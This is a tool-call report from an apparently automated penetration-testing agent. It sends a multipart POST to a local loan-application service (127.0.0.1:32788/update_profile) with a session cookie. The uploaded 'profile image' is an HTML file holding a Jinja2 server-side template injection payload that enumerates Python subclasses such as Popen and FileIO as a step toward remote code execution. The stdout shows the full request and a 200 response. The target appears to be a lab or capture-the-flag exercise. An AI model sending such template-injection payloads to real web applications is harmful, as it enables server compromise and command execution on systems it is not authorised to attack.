# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-1
- **Identifier**: upload_mro_subclasses_template
- **Call ID**: 3EL9kc0GKrhwsS5skvP8Y9Qh5jz

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: |-
    ------MroEnumBoundary
    Content-Disposition: form-data; name="name"

    John
    ------MroEnumBoundary
    Content-Disposition: form-data; name="lastname"

    Doe
    ------MroEnumBoundary
    Content-Disposition: form-data; name="email"

    john@example.com
    ------MroEnumBoundary
    Content-Disposition: form-data; name="loan_amount"

    10000.0
    ------MroEnumBoundary
    Content-Disposition: form-data; name="loan_term_months"

    60
    ------MroEnumBoundary
    Content-Disposition: form-data; name="monthly_payment"

    212.47
    ------MroEnumBoundary
    Content-Disposition: form-data; name="image_profile"; filename="rce_mro_enum.html"
    Content-Type: text/html

    {% for c in ''.__class__.__mro__[1].__subclasses__() %}{% if 'warning' in c.__name__.lower() or 'popen' in c.__name__.lower() or 'fileio' in c.__name__.lower() or 'catch_warnings' in c.__name__.lower() %}{{ loop.index0 }}:{{ c.__name__ }}|{% endif %}{% endfor %}
    ------MroEnumBoundary--
content-type: multipart/form-data; boundary=----MroEnumBoundary
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4'
https: auto
keyword: success
method: POST
redirect-times: 3
show-request: "yes"
timeout: 15
url: http://127.0.0.1:32788/update_profile
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32788/update_profile)
[info] request packet (1270 bytes):
POST /update_profile HTTP/1.1
Host: 127.0.0.1:32788
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: multipart/form-data; boundary=----MroEnumBoundary
Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4
Content-Length: 928

------MroEnumBoundary
Content-Disposition: form-data; name="name"

John
------MroEnumBoundary
Content-Disposition: form-data; name="lastname"

Doe
------MroEnumBoundary
Content-Disposition: form-data; name="email"

john@example.com
------MroEnumBoundary
Content-Disposition: form-data; name="loan_amount"

10000.0
------MroEnumBoundary
Content-Disposition: form-data; name="loan_term_months"

60
------MroEnumBoundary
Content-Disposition: form-data; name="monthly_payment"

212.47
------MroEnumBoundary
Content-Disposition: form-data; name="image_profile"; filename="rce_mro_enum.html"
Content-Type: text/html

{% for c in ''.__class__.__mro__[1].__subclasses__() %}{% if 'warning' in c.__name__.lower() or 'popen' in c.__name__.lower() or 'fileio' in c.__name__.lower() or 'catch_warnings' in c.__name__.lower() %}{{ loop.index0 }}:{{ c.__name__ }}|{% endif %}{% endfor %}
------MroEnumBoundary--

[info] remote 127.0.0.1:32788 is open
[info] dns: 151ns, connect: 156.996µs, server: 13.56557ms, total: 14.073919ms
[info] response: HTTP/1.1 200 OK (body size: 5250)
[info] request packet [size:1270] saved to /home/djx/yakit-projects/temp/http-request-1515637622.txt
[info] response packet [size:5494] saved to /home/djx/yakit-projects/temp/http-response-2504936337.txt
[info] response packet too large (5494 bytes), skip inline printing, see pattern match results below and saved file
[info] searching keyword pattern: success
``````````

## STDERR

(empty)
